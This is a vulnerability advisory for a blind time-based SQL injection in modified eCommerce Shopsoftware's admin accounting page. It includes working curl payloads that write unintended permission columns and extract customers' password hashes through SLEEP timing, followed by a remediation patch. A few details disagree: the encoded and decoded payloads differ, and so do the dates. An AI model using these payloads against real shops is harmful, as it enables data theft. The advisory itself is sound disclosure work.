# modified eCommerce Shopsoftware - SQL Injection in `admin/accounting.php`

| Field                 | Value                                                                                                         |
| --------------------- | ------------------------------------------------------------------------------------------------------------- |
| **Advisory ID**       | [GHSA-hp6v-pjgq-q8pw](https://github.com/modified-shop/modified-shop/security/advisories/GHSA-hp6v-pjgq-q8pw) ;  |
| **CVE ID**            | [CVE-2026-151100](https://nvd.nist.gov/vuln/detail/cve-2026-151100)                                                                                              |
| **Title**             | Blind Time-Based SQL Injection in `admin/accounting.php`                                                      |
| **Affected Product**  | modified eCommerce Shopsoftware                                                                               |
| **Affected Versions** | <= v3.3.0                                                                                                     |
| **Fixed Versions**    | v3.3.1                                                                                                        |
| **CWE**               | CWE-89: Improper Neutralization of Special Elements used in an SQL Command                                    |
| **CVSS v3.1 Score**   | Vendor: 3.8 (Low) // VulDB : 6.3 (Medium)                                                                     |
| **CVSS v3.1 Vector**  | AV:N/AC:L/PR:H/UI:N/S:U/C:L/I:L/A:N                                                                           |
| **Reporter**          | [V1r4l3xpl017](https://github.com/V1r4l3xpl017), [Bl4dSc4n](https://github.com/carlosalbertotuma)             |
| **Vendor**            | modified-shop.org                                                                                             |
| **Status**            | Published                                                                                                     |
| **Disclosure Date**   | 2026-12-11                                                                                                    |

---

## Summary


> The `/admin/accounting.php` form fails to sanitize the `access[]` array keys, passing as is inside an update query, leading to a SQL Injection capable of: (a): write into columns outside of what the frontend exposes, (b) exfiltrate any data from the database via blind SQL Injection, including password hashes from other admins and customers, even without permission to access other those features (lateral escalation and privilege abuse).  

---

## Affected Component

- **File(s):** `admin/accounting.php`
- **Function(s) / Endpoint(s):**  POST `action=save`
- **Parameter(s):** `access[]`

---

## Vulnerability Details

### Root Cause

The `save` action retrieves the `$_POST[access][]` data parameter array as-is, without a proper escape and sanitize process

**Source: `save` action case**
```php
// admin/accounting.php:42-45
if (isset($_POST['access'])) foreach($_POST['access'] as $key){
  xtc_db_query("UPDATE ".TABLE_ADMIN_ACCESS."
			   SET ".$key." = '1'
			 WHERE customers_id = '".(int)$_GET['cID']."'");
}
```

The `$key` iteration variable is appended cleanly into the query, without being validated against a list of existing columns already fetched in `$fields` variable (line 31). 

Its worth mentioning that the injection could not bypass the `WHERE` clause: a trailing `-- -` (comment symbol) on `$key`  only comments until the line break of the multi line string, and the `cID` has a type cast to `int`, limiting the blast radius only to the `cID` choose by the attacker.
### Preconditions

- **Authentication required** — the attacker needs to have a valid session from a compromised `admin` account
- **Accounting access** — the compromised account needs to have access to the `accounting` page, for `xtc_check_permission` passing

---

## Proof of Concept

### Environment

- Target: v3.3.0, running on `http://127.0.0.1:8080` via Docker containers
- Authenticated as: **admin** user with access to `admin/accounting.php`

### PoC 1: Multiple columns write outside UI options

As the template to be injected is `SET <$key> = '1'`, if `$key` ends with a loose column name, the  ` = '1'` part applies correctly without raising a syntax error.
#### Steps to Reproduce

1. Authenticate as `admin` and obtain a valid session cookie (`MODsid`).
2. Choose a customer ID as target (`cID = 5` in this PoC)
3. Send the following request:

```bash
curl -i 'http://127.0.0.1:8080/admin/accounting.php?action=save&cID=5'  \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'Cookie: MODsid=<session-id>' \
    --data-binary 'access%5B%5D=accounting%3D1%2Cconfiguration%3D1%2Ccustomers'
```

Injected: `accounting=1,configuration=1,customers`, URL encoded

Resulting SQL: `UPDATE admin_access SET accounting=1,configuration=1,customers = '1' WHERE customers_id = '5'`
### PoC 2: Blind Time based SQLi 

`$key` can contain a sub query instead of a valid value, with the possibility of referencing another tables (e.g: `customers` )
#### Steps to Reproduce

1. Authenticate as `admin` and obtain a valid session cookie (`MODsid`).
2. Choose a customer ID as target (`cID = 5` in this PoC)
3. Send the following request:

```bash
curl -i 'http://127.0.0.1:8080/admin/accounting.php?action=save'  \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'Cookie: MODsid=<session-id>' \
    --data-binary 'access%5B%5D=accounting%3D(SELECT+IF(SUBSTRING((SELECT+customers_password+FROM+customers+WHERE+customers_id%3D5)%2C1%2C1)%3D%270%27%2CSLEEP(5)%2C0))%2Ccustomers'
```

Injected: `accounting=(SELECT IF(SUBSTRING((SELECT customers_password FROM customers WHERE customers_id=5),1,1)='a',SLEEP(5),0)),customers`

Resulting SQL: 
```SQL
UPDATE admin_access
   SET accounting=(SELECT IF(SUBSTRING((SELECT customers_password FROM customers WHERE customers_id=5),1,1)='a',SLEEP(5),0)),customers = '1'
 WHERE customers_id = '5'
```

The nested `SELECT` query in this example will assert the first character of the `customer_password` column from the user with `customer_id = '5'`. It will check if `a`  matches the first character of the password hash, triggering `SLEEP(5)` if a match is found, delaying the response in 5 seconds.

This approach permits the attacker to analyze the response timing and, with a brute force script which iterates over all printable characters, automate the exfiltration of data from any table and any column. 

![](images/POC_1.png)
---
## Impact

A compromised `admin` account with only `accounting` access can:
* write at any column outside of what the UI exposes
* exfiltrate data from any database and table via blind SQLi, including password hashes of other admins and customers (even without permission to access components besides `accounting`)
---

## Suggested Remediation

Validate the `$key` against the same list of columns previously validated against `$fields`, rejecting any value outside of it:

### Before
```php
# admin/accounting:29-47

$fields = xtc_db_query("SHOW COLUMNS FROM `".TABLE_ADMIN_ACCESS."` FROM `".DB_DATABASE."`");
$columns = xtc_db_num_rows($fields);

while ($field = xtc_db_fetch_array($fields)) {
  if ($field['Field'] != 'customers_id') {
	xtc_db_query("UPDATE ".TABLE_ADMIN_ACCESS."
					 SET ".$field['Field']." = '0'
				   WHERE customers_id = '".(int)$_GET['cID']."'");
  }
}

if (isset($_POST['access'])) foreach($_POST['access'] as $key){
  xtc_db_query("UPDATE ".TABLE_ADMIN_ACCESS."
				   SET ".$key." = '1'
				 WHERE customers_id = '".(int)$_GET['cID']."'");
}
xtc_redirect(xtc_href_link(FILENAME_CUSTOMERS, xtc_get_all_get_params(array('cID','action')).'cID=' . (int)$_GET['cID'], 'NONSSL'));
break;
```

### After 
```php
# admin/accounting:29-47

$fields = xtc_db_query("SHOW COLUMNS FROM `".TABLE_ADMIN_ACCESS."` FROM `".DB_DATABASE."`");
$valid_columns = array();      // <--- validated array of field names 
while ($field = xtc_db_fetch_array($fields)) {
  if ($field['Field'] != 'customers_id') {
    $valid_columns[] = $field['Field'];   // <--- append to array after assertion
    xtc_db_query("UPDATE ".TABLE_ADMIN_ACCESS."
                     SET `".$field['Field']."` = '0'
                   WHERE customers_id = '".(int)$_GET['cID']."'");
  }
}

if (isset($_POST['access']) && is_array($_POST['access'])) {
  foreach ($_POST['access'] as $key) {
    if (!in_array($key, $valid_columns, true)) {
      continue; // <--- ignores anything outside the defined valid array 
    }
    
    // back tick wrapping $key added for defense in depth 
    xtc_db_query("UPDATE ".TABLE_ADMIN_ACCESS."
                     SET `".$key."` = '1'
                   WHERE customers_id = '".(int)$_GET['cID']."'");
  }
}
```

#### Key points
- The allow list (`in_array($key, $valid_columns, true)`) is the line that eliminates the injection
- Wrapped the `$key` in back tick as a defense in depth

---

## Timeline

| Date       | Event                                                                |
| ---------- | -------------------------------------------------------------------- |
| 2026-11-11 | Vulnerability discovered and validated locally (Static review + PoC) |
| 2026-11-13 | Reported to vendor and VulDB                                         |
| 2026-11-19 | Second vendor contact through email                                  |
| 2026-11-19 | Vendor acknowledged; Fix in main branch                              |
| 2026-12-08 | Fix released and Advisory public disclosed                           |
| 2026-12-14 | CVE created and NVD publish                                          |

---

## Credits

* [V1r4l3xpl017](https://github.com/V1r4l3xpl017)
* [Bl4dSc4n](https://github.com/carlosalbertotuma)

---


